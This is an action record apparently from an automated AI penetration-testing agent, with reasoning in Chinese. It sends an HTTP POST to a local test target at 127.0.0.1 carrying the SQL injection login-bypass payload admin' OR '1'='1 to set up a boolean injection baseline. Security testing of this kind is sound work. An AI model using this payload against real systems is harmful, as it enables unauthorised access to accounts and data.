# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送恒真注入payload建立True基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; 期望返回{\"response\":\"Success\"}或不同内容以确认True基线；若与False基线相同则切换payload","directly_call_identifier":"sqli_true_baseline_admin_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' OR '1'='1\u0026password=anything\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/index.php"},"human_readable_thought":"发送恒真注入payload建立True基线","next_movements":[{"id":"sqli_false_baseline","op":"done"},{"id":"sqli_true_baseline","op":"doing"}]}
```

